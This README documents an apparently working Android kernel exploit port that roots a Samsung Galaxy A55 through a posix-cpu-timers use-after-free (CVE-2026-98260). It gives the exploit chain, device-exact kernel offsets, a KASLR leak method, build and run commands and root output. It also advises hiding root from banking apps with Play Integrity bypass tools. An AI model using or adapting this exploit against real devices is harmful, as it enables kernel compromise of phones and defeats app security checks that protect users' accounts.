# SamTimer-a55x

**SamTimer port for Samsung Galaxy A55 5G (SM-A556E / a55x / S5E8845)**

Port of **SamTimer** (`yoro1836/SamTimer`, `umhpipe` mode) to device-exact kernel `6.1.162-android14-11` (firmware `A556EXXUIEZJ1`). Achieves root via **CVE-2026-98260** (posix-cpu-timers UAF) → pipe kernel r/w → fake `work_struct` → `call_usermodehelper` → `ksud` late-load (KernelSU-Next), **without** fake-cred/KDP.

## 🎯 Status

| Component | Status |
|-----------|--------|
| Exploit chain (umhpipe) | ✅ Working (~15s) |
| Root access | ✅ `uid=0`, `context=u:r:ksu:s0` |
| SELinux | ✅ Enforcing (restored) |
| Kernel module | ✅ Loaded (`kernelsu`) |
| Persistence | ❌ Per-boot only (reboot = re-run) |

## 📁 Structure

```
samtimer-a55x/
├── timer.c              # Payload (umhpipe mode)
├── offsets.h            # Device-exact offsets (link-time VA)
├── Makefile             # Build with NDK r29
├── stage.sh             # Deploy + test script
├── samtimer             # Stripped binary (66KB, arm64/Android 21)
├── assets/
│   └── ksud             # Custom ksud + embedded A556 LKM (android14-6.1)
├── reference/
│   └── a55x-profile.h   # Kernel profile (VA layout, struct offsets, BTF)
└── .github/workflows/
    └── build-ksud.yml   # GitHub Actions: build custom ksud + LKM
```

## 🔨 Build

```bash
export ANDROID_NDK_HOME=$HOME/downloads/android-ndk-r29
make              # -> ./samtimer (66KB stripped)
```

## 🚀 Usage

```bash
# 1. Push & verify gate
sh stage.sh gate

# 2. Full chain (root + KernelSU late-load)
sh stage.sh umhpipe

# 3. Verify
adb shell 'su -c id; getenforce; cat /proc/modules | grep kernelsu'
# uid=0(root) gid=0(root) context=u:r:ksu:s0
# Enforcing
# kernelsu 512000 1 - Live 0x0000000000000000 (O)
```

**Stage modes:**
| Mode | Description |
|------|-------------|
| `gate` | Page event discovery + tracefs writability check |
| `leak` | Cred leak test (cred mode) |
| `umhread` | Pipe bootstrap + wq/pwq/pool read (dry run) |
| `umhpipe` | **Full chain**: pipe r/w → UMH → ksud late-load |

## 📋 Key Offsets (link-time, +KASLR slide at runtime)

| Constant | Value |
|----------|-------|
| `STATIC_TIMER_SITE` | `0xffffffc008194f00` |
| `SELINUX_STATE_STATIC` | `0xffffffc00a5c9318` |
| `SYSTEM_UNBOUND_WQ_STATIC` | `0xffffffc00a2cac60` |
| `UMH_EXEC_WORK_STATIC` | `0xffffffc0080d4554` |
| `ANON_PIPE_BUF_OPS_STATIC` | `0xffffffc00920d190` |
| `CREDS_FAST_HASH_STATIC` | `0xffffffc00a64d868` |
| `VMEMMAP_BASE` | `0xfffffffe00000000` |
| `MEMSTART_ADDR` | `0x80000000` |
| `OFF_TASK_CRED` / `OFF_TASK_LOGINUID` | `0x838` / `0x8F8` |

KASLR slide leaked at runtime via `sched_blocked_reason` (event 106).

## ✅ Results (SM-A556E, A556EXXUIEZJ1)

```
uid=0(root) gid=0(root) context=u:r:ksu:s0
Enforcing
kernelsu 512000 1 - Live 0x0000000000000000 (O)
```

- **Time**: ~15s (0 zombies, SELinux Enforcing)
- **KernelSU**: v3.4.2 spoofed (`kqvdie.zeykvw.hpbcyd`)
- **SELinux**: Restored to Enforcing via helper
- **Module**: `kernelsu` loaded, Live

## ⚠️ Notes

- **Temproot only**: Module gone after reboot → re-run `umhpipe`
- **Custom ksud**: embeds `android14-6.1_kernelsu.ko` built from the A556EXXUIEZJ1 kernel; no corrupt-`.ko` workaround needed
- **Banking apps**: Use KernelSU Hide Root + PlayIntegrityFix (Play Integrity ✅)
- **Not for production devices**: Per-boot temporary root

## 🔧 Custom ksud Build (Fixes late-load)

Bundled `assets/ksud`:
- built from `pascua28/KernelSU-Next-Samsung` (`dev`, v3.2.0, version 33129)
- embedded `android14-6.1_kernelsu.ko`, vermagic `6.1.162-android14-11`
- Samsung opts: `KDP`, `RKP`, `DEFEX`, `NO_PATCH_TEXT`
- sha256: `38cc7581048c99cc95a5edcd8543471db091a5fd3ee3b1cb4ce7fc5a8d0d02f4`


The bundled `assets/ksud` is already a custom build (KernelSU-Next-Samsung + A556 LKM). To rebuild:

```bash
# Local build (WSL2/Linux) - instabox has 60s timeout
git clone https://github.com/pascua28/KernelSU-Next-Samsung
cd KernelSU-Next-Samsung
./build-all.sh android14-6.1
# Output: kernelsu-android14-6.1.ko + ksud-android14-6.1-kdp
```

Or use GitHub Actions: [.github/workflows/build-ksud.yml](.github/workflows/build-ksud.yml)

## 📚 References

- Original SamTimer: `yoro1836/SamTimer`
- KernelSU-Next Samsung: `pascua28/KernelSU-Next-Samsung`
- CVE-2026-98260: posix-cpu-timers UAF

## ⚖️ License

Educational/research purposes only. **Not for production use.** Root is temporary (per-boot). Not responsible for device damage or policy violations.